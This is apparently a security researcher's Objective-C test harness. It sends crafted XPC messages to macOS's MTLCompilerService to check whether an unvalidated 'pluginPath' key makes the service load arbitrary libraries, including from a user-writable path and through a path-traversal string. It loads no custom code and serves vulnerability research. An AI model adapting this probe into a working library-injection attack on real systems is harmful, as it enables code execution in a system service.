// mtl_pluginpath_test.m -- Test pluginPath handling in MTLCompilerService
// Sends XPC messages with pluginPath set to known system library paths
// to observe whether MTLCompilerService attempts dlopen on the specified path.
//
// SAFETY: Uses only existing system library paths. Does NOT create or
// load custom dylibs. Observation-only test.
//
// Build:
//   clang -framework Foundation -framework Metal -fobjc-arc \
//     -o mtl_pluginpath_test mtl_pluginpath_test.m
//
// Usage:
//   ./mtl_pluginpath_test
//
// Monitor (run in separate terminals BEFORE launching):
//   Terminal 1: log stream --predicate 'process == "MTLCompilerService"' --timeout 30
//   Terminal 2: sudo fs_usage -w -f filesystem MTLCompilerService
//
// Date: 2026-04-22

#import <Foundation/Foundation.h>
#include <xpc/xpc.h>
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <dlfcn.h>

// ---- Utility: describe an xpc_object for logging ----
static NSString *describeXPCObject(xpc_object_t obj) {
    if (!obj) return @"(null)";
    char *desc = xpc_copy_description(obj);
    NSString *s = [NSString stringWithUTF8String:desc];
    free(desc);
    return s;
}

// ---- Create XPC connection to MTLCompilerService ----
static xpc_connection_t createConnection(void) {
    xpc_connection_t conn = xpc_connection_create("com.apple.MTLCompilerService", NULL);
    if (!conn) {
        NSLog(@"[FAIL] Could not create XPC connection");
        return NULL;
    }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        xpc_type_t type = xpc_get_type(event);
        if (type == XPC_TYPE_ERROR) {
            if (event == XPC_ERROR_CONNECTION_INVALID) {
                NSLog(@"[XPC-EVENT] Connection invalid");
            } else if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
                NSLog(@"[XPC-EVENT] Connection interrupted (service crashed?)");
            } else {
                NSLog(@"[XPC-EVENT] Error: %@", describeXPCObject(event));
            }
        } else {
            NSLog(@"[XPC-EVENT] Event: %@", describeXPCObject(event));
        }
    });

    xpc_connection_resume(conn);
    return conn;
}

// ---- Send handshake (requestType 9) ----
static BOOL sendHandshake(xpc_connection_t conn, uint64_t connId) {
    NSLog(@"--- Sending handshake (requestType 9, connectionId %llu) ---", connId);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(msg, "requestType", 9);
    xpc_dictionary_set_uint64(msg, "connectionId", connId);

    NSLog(@"[SEND] %@", describeXPCObject(msg));

    xpc_object_t reply = xpc_connection_send_message_with_reply_sync(conn, msg);
    if (!reply) {
        NSLog(@"[FAIL] No reply to handshake");
        return NO;
    }

    xpc_type_t rtype = xpc_get_type(reply);
    if (rtype == XPC_TYPE_ERROR) {
        NSLog(@"[FAIL] Handshake error: %@", describeXPCObject(reply));
        return NO;
    }

    NSLog(@"[RECV] Handshake reply: %@", describeXPCObject(reply));
    return YES;
}

// ---- Test: Send message with pluginPath ----
// From RE analysis:
//   1. pluginPath is extracted via xpc_dictionary_get_string(msg, "pluginPath")
//   2. targetData is extracted via xpc_dictionary_get_value(msg, "targetData")
//   3. MTLCodeGenServiceSetPluginPath(service, pluginPath, targetDataPtr, targetDataLen)
//      is called with NO path validation
//   4. Returns -1 on failure -> "Could not load compiler plugin at %s"
//   5. On success, continues to compileRequestMain()
//
// We test with system library paths to see if the service attempts to load them.
// The function is resolved from the MTLCompiler framework via dlsym.
static void testPluginPath(xpc_connection_t conn, uint64_t connId,
                           const char *pluginPath, const char *testLabel) {
    NSLog(@"=== TEST: %s ===", testLabel);
    NSLog(@"[TEST] pluginPath = \"%s\"", pluginPath);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(msg, "requestType", 0);
    xpc_dictionary_set_uint64(msg, "connectionId", connId);
    // Use valid llvmVersion so dlopen succeeds and SetPluginPath is resolved
    xpc_dictionary_set_uint64(msg, "llvmVersion", 0x7d18);

    // Set pluginPath -- the key under test
    xpc_dictionary_set_string(msg, "pluginPath", pluginPath);

    // Minimal targetData (4 bytes, nonzero)
    uint8_t targetBytes[4] = {0x01, 0x00, 0x00, 0x00};
    xpc_object_t targetData = xpc_data_create(targetBytes, sizeof(targetBytes));
    xpc_dictionary_set_value(msg, "targetData", targetData);

    // Minimal data blob (required by the handler)
    uint8_t dataBytes[16] = {0};
    xpc_dictionary_set_data(msg, "data", dataBytes, sizeof(dataBytes));

    // Empty sandbox tokens
    xpc_object_t tokens = xpc_array_create(NULL, 0);
    xpc_dictionary_set_value(msg, "sandboxTokens", tokens);

    NSLog(@"[SEND] %@", describeXPCObject(msg));

    xpc_object_t reply = xpc_connection_send_message_with_reply_sync(conn, msg);
    if (!reply) {
        NSLog(@"[RECV] No reply (connection may have died)");
        return;
    }

    xpc_type_t rtype = xpc_get_type(reply);
    if (rtype == XPC_TYPE_DICTIONARY) {
        NSLog(@"[RECV] Dictionary reply:");
        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
            NSLog(@"[RECV]   key=%s type=%s value=%@",
                  key,
                  xpc_type_get_name(xpc_get_type(value)),
                  describeXPCObject(value));
            return true;
        });

        // Check for error message containing our path
        const char *replyStr = xpc_dictionary_get_string(reply, "errorMessage");
        if (replyStr) {
            NSLog(@"[RECV] errorMessage: %s", replyStr);
        }

        // Check for data reply (would indicate successful plugin load)
        size_t dataLen = 0;
        const void *replyData = xpc_dictionary_get_data(reply, "data", &dataLen);
        if (replyData) {
            NSLog(@"[RECV] data reply: %zu bytes", dataLen);
        }

        // Check status code
        int64_t status = xpc_dictionary_get_int64(reply, "status");
        NSLog(@"[RECV] status: %lld", status);

    } else if (rtype == XPC_TYPE_ERROR) {
        if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
            NSLog(@"[RECV] CONNECTION INTERRUPTED -- service crashed processing pluginPath!");
            NSLog(@"[!!] This means MTLCodeGenServiceSetPluginPath was reached and");
            NSLog(@"[!!] attempted to process the path. Check crash logs for details.");
        } else {
            NSLog(@"[RECV] Error: %@", describeXPCObject(reply));
        }
    } else {
        NSLog(@"[RECV] Unexpected: %@", describeXPCObject(reply));
    }
}

// ---- Test: pluginPath without targetData ----
static void testPluginPathNoTargetData(xpc_connection_t conn, uint64_t connId,
                                        const char *pluginPath) {
    NSLog(@"=== TEST: pluginPath WITHOUT targetData ===");
    NSLog(@"[TEST] pluginPath = \"%s\"", pluginPath);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(msg, "requestType", 0);
    xpc_dictionary_set_uint64(msg, "connectionId", connId);
    xpc_dictionary_set_uint64(msg, "llvmVersion", 0x7d18);
    xpc_dictionary_set_string(msg, "pluginPath", pluginPath);
    // Intentionally NOT setting targetData -- RE shows this results in
    // uVar9=0, uVar5=0 being passed to SetPluginPath

    uint8_t dataBytes[16] = {0};
    xpc_dictionary_set_data(msg, "data", dataBytes, sizeof(dataBytes));
    xpc_object_t tokens = xpc_array_create(NULL, 0);
    xpc_dictionary_set_value(msg, "sandboxTokens", tokens);

    NSLog(@"[SEND] %@", describeXPCObject(msg));

    xpc_object_t reply = xpc_connection_send_message_with_reply_sync(conn, msg);
    if (!reply) {
        NSLog(@"[RECV] No reply");
        return;
    }

    xpc_type_t rtype = xpc_get_type(reply);
    if (rtype == XPC_TYPE_DICTIONARY) {
        NSLog(@"[RECV] Reply: %@", describeXPCObject(reply));
    } else if (rtype == XPC_TYPE_ERROR) {
        if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
            NSLog(@"[RECV] CONNECTION INTERRUPTED -- service crashed");
        } else {
            NSLog(@"[RECV] Error: %@", describeXPCObject(reply));
        }
    }
}

// ---- Test: pluginPath pointing to nonexistent path ----
static void testPluginPathNonexistent(xpc_connection_t conn, uint64_t connId) {
    NSLog(@"=== TEST: pluginPath with nonexistent path ===");
    const char *path = "/System/Library/PrivateFrameworks/NONEXISTENT_TEST_PATH.framework/plugin";
    NSLog(@"[TEST] pluginPath = \"%s\"", path);

    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_uint64(msg, "requestType", 0);
    xpc_dictionary_set_uint64(msg, "connectionId", connId);
    xpc_dictionary_set_uint64(msg, "llvmVersion", 0x7d18);
    xpc_dictionary_set_string(msg, "pluginPath", path);

    uint8_t targetBytes[4] = {0x01, 0x00, 0x00, 0x00};
    xpc_object_t targetData = xpc_data_create(targetBytes, sizeof(targetBytes));
    xpc_dictionary_set_value(msg, "targetData", targetData);

    uint8_t dataBytes[16] = {0};
    xpc_dictionary_set_data(msg, "data", dataBytes, sizeof(dataBytes));
    xpc_object_t tokens = xpc_array_create(NULL, 0);
    xpc_dictionary_set_value(msg, "sandboxTokens", tokens);

    NSLog(@"[SEND] %@", describeXPCObject(msg));

    xpc_object_t reply = xpc_connection_send_message_with_reply_sync(conn, msg);
    if (!reply) {
        NSLog(@"[RECV] No reply");
        return;
    }

    xpc_type_t rtype = xpc_get_type(reply);
    if (rtype == XPC_TYPE_DICTIONARY) {
        NSLog(@"[RECV] Reply: %@", describeXPCObject(reply));
        // Key indicator: error message should contain our path if SetPluginPath
        // attempted to load it and failed
    } else if (rtype == XPC_TYPE_ERROR) {
        if (reply == XPC_ERROR_CONNECTION_INTERRUPTED) {
            NSLog(@"[RECV] CONNECTION INTERRUPTED -- service crashed");
        } else {
            NSLog(@"[RECV] Error: %@", describeXPCObject(reply));
        }
    }
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        NSLog(@"=== MTLCompilerService pluginPath Test ===");
        NSLog(@"PID: %d, UID: %d", getpid(), getuid());
        NSLog(@"");
        NSLog(@"IMPORTANT: For full observation, run these in separate terminals:");
        NSLog(@"  Terminal 1: log stream --predicate 'process == \"MTLCompilerService\"' --timeout 60");
        NSLog(@"  Terminal 2: sudo fs_usage -w -f filesystem MTLCompilerService");
        NSLog(@"");
        NSLog(@"Press Enter when monitoring is ready (or just wait)...");

        // Give user 3 seconds to set up monitoring
        sleep(3);

        // Each test uses a fresh connection because the service may crash
        // (MTLCompilerService is _MultipleInstances=true, so each connection
        // gets its own process)

        // ---- Test A: Handshake + pluginPath with system library ----
        NSLog(@"\n========== TEST A: System library as pluginPath ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                if (sendHandshake(conn, 100)) {
                    NSLog(@"[OK] Handshake succeeded, now sending pluginPath message");
                }
                // Note: even if handshake "fails" on a fresh connection, the
                // service may still accept subsequent messages. Send anyway.
                // Use a DIFFERENT connection for the actual test since requestType 9
                // doesn't init the compiler context.
                xpc_connection_cancel(conn);
            }
        }

        // Fresh connection for the actual pluginPath test
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPath(conn, 101,
                    "/usr/lib/libSystem.B.dylib",
                    "pluginPath = /usr/lib/libSystem.B.dylib (system library)");
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        // ---- Test B: pluginPath with MTLCompiler's own framework ----
        NSLog(@"\n========== TEST B: MTLCompiler framework as pluginPath ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPath(conn, 102,
                    "/System/Library/PrivateFrameworks/MTLCompiler.framework/Versions/32024/MTLCompiler",
                    "pluginPath = MTLCompiler framework itself");
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        // ---- Test C: pluginPath with nonexistent path ----
        // This tests whether we get the "Could not load compiler plugin at %s"
        // error message back -- proving the path reaches SetPluginPath
        NSLog(@"\n========== TEST C: Nonexistent path as pluginPath ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPathNonexistent(conn, 103);
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        // ---- Test D: pluginPath without targetData ----
        NSLog(@"\n========== TEST D: pluginPath without targetData ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPathNoTargetData(conn, 104,
                    "/usr/lib/libSystem.B.dylib");
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        // ---- Test E: pluginPath pointing to user-writable location ----
        // We do NOT create any file here -- we just specify a path in a
        // user-writable directory to see if the service attempts to access it.
        // fs_usage will reveal the access attempt.
        NSLog(@"\n========== TEST E: User-writable path (no file exists) ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPath(conn, 105,
                    "/Users/dmaynor/code/apple-vuln-research/.tmp/fake_plugin.dylib",
                    "pluginPath = user-writable path (file does not exist)");
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        // ---- Test F: path traversal attempt ----
        NSLog(@"\n========== TEST F: Path traversal in pluginPath ==========");
        {
            xpc_connection_t conn = createConnection();
            if (conn) {
                testPluginPath(conn, 106,
                    "/System/Library/../../usr/lib/libSystem.B.dylib",
                    "pluginPath = path traversal (../.. to /usr/lib/libSystem.B.dylib)");
                sleep(1);
                xpc_connection_cancel(conn);
            }
        }

        NSLog(@"\n=== All tests complete ===");
        NSLog(@"Check the following for evidence:");
        NSLog(@"  1. Log stream output for 'Could not load compiler plugin at' messages");
        NSLog(@"  2. fs_usage output for open/stat calls on the specified paths");
        NSLog(@"  3. Crash reports: ~/Library/Logs/DiagnosticReports/MTLCompilerService-*.ips");
        NSLog(@"");
        NSLog(@"If test C returns 'Could not load compiler plugin at /System/Library/.../NONEXISTENT'");
        NSLog(@"then pluginPath is passed directly to the load function with NO validation.");
    }
    return 0;
}
